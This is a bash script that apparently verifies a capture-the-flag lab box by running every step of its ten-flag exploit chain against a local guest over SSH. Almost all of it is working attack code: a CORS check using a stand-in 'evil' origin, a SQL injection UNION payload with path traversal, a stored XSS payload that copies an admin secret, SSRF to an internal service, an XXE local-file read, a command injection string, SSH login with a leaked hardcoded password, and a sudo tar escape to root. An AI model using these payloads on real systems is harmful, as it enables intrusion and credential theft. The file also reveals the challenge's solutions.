#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Push2024!"
ADMIN_TOKEN="integrations-admin-review-9f2d"
INTERNAL_TOKEN="intg-ctrl-plane-f81c9a"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-expert-integrationspush:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: info disclosure (archive draft) + IDOR + CORS misconfig (/api/integration-account/2) =="
HINT=$(SSH "curl -s http://localhost:5000/archive/integrations_notes_draft.txt")
echo "$HINT" | grep -q "account id 2" || { echo "info-disclosure hint missing expected content" >&2; exit 1; }
CORS_HEADERS=$(SSH "curl -s -D - -o /dev/null -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/integration-account/2")
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-origin: https://evil-flag1.example' || { echo "Origin not reflected -- CORS bug not present as designed!" >&2; exit 1; }
echo "$CORS_HEADERS" | grep -qi 'access-control-allow-credentials: true' || { echo "Credentials not allowed -- CORS bug not present as designed!" >&2; exit 1; }
F1=$(SSH "curl -s -H 'Origin: https://evil-flag1.example' http://localhost:5000/api/integration-account/2" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"

echo "== Flag 2: SQLi UNION leak of a disguised-upload path, then path traversal download =="
ENCODED_PAYLOAD=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"zzz' UNION SELECT 999, path, path FROM integration_exports WHERE id=501-- \"))")
LEAKED_PATH=$(SSH "curl -s 'http://localhost:5000/search-integrations?q=$ENCODED_PAYLOAD'" | grep -oE '#999 -- [^<]+' | sed 's/#999 -- //')
ENCODED_FILE=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$LEAKED_PATH")
F2=$(SSH "curl -s 'http://localhost:5000/download?file=$ENCODED_FILE'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: business logic (credits) -> CSRF/clickjacking-gated verify -> stored XSS -> bot exfil =="
SSH "curl -s -X POST http://localhost:5000/integrations/credits-adjust -H 'Content-Type: application/json' -d '{\"seller_id\":1,\"items\":[{\"price\":10,\"qty\":1}]}'" >/dev/null
HEADERS3=$(SSH "curl -sI 'http://localhost:5000/admin/verify-seller' --cookie 'admin_token=$ADMIN_TOKEN'")
if echo "$HEADERS3" | grep -qi 'x-frame-options\|content-security-policy'; then
    echo "Anti-framing header present on /admin/verify-seller -- box is not vulnerable as designed!" >&2
    exit 1
fi
SSH "curl -s 'http://localhost:5000/admin/verify-seller?seller_id=1' --cookie 'admin_token=$ADMIN_TOKEN'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/product/1/review --data-urlencode 'author=attacker' --data-urlencode 'body=<script>document.getElementById(\"exfil-slot\").textContent = document.getElementById(\"admin-secret\").textContent;</script>'" >/dev/null
SSH "curl -s -X POST http://localhost:5000/admin/run-review-bot --cookie 'admin_token=$ADMIN_TOKEN' --data 'product_id=1'" >/dev/null
sleep 2
F3=$(SSH "curl -s http://localhost:5000/admin/bot-result --cookie 'admin_token=$ADMIN_TOKEN'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: SSRF -- webhook verifier reaches the loopback-only internal control-plane =="
F4=$(SSH "curl -s -X POST http://localhost:5000/integrations/verify-webhook -H 'Content-Type: application/json' -d '{\"url\":\"http://127.0.0.1:8600/internal/integrations-status?auth=$INTERNAL_TOKEN\"}'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: XXE -- bulk catalog sync resolves a local-file external entity =="
XXE_B64=$(printf '%s' '<?xml version="1.0"?>
<!DOCTYPE catalog [
  <!ENTITY xxe SYSTEM "file:///app/data/integration_secrets.txt">
]>
<catalog><product><name>&xxe;</name></product></catalog>' | base64 -w0)
SSH "echo $XXE_B64 | base64 -d > /tmp/xxe_payload.xml && curl -s -F 'catalog=@/tmp/xxe_payload.xml;type=text/xml' http://localhost:5000/seller/1/upload-image" > /tmp/xxe_resp.$$.json
F5=$(grep -oE 'HLC\{[a-f0-9]{10}\}' /tmp/xxe_resp.$$.json)
rm -f /tmp/xxe_resp.$$.json
check 5 "$F5"

echo "== Flag 6: OS command injection -- unsanitized host in the supplier ping diagnostic =="
F6=$(SSH "curl -s -X POST http://localhost:5000/integrations/ping-supplier -H 'Content-Type: application/json' -d '{\"host\":\"127.0.0.1; cat /app/data/.diagnostics/cmdinj_flag.txt\"}'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'sync_svc' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'tar' GTFOBins escape =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /var/log/palimpsest_ops.log | tar xO'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null sync_svc@localhost 'sudo tar cf - /root/root.txt | tar xO'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
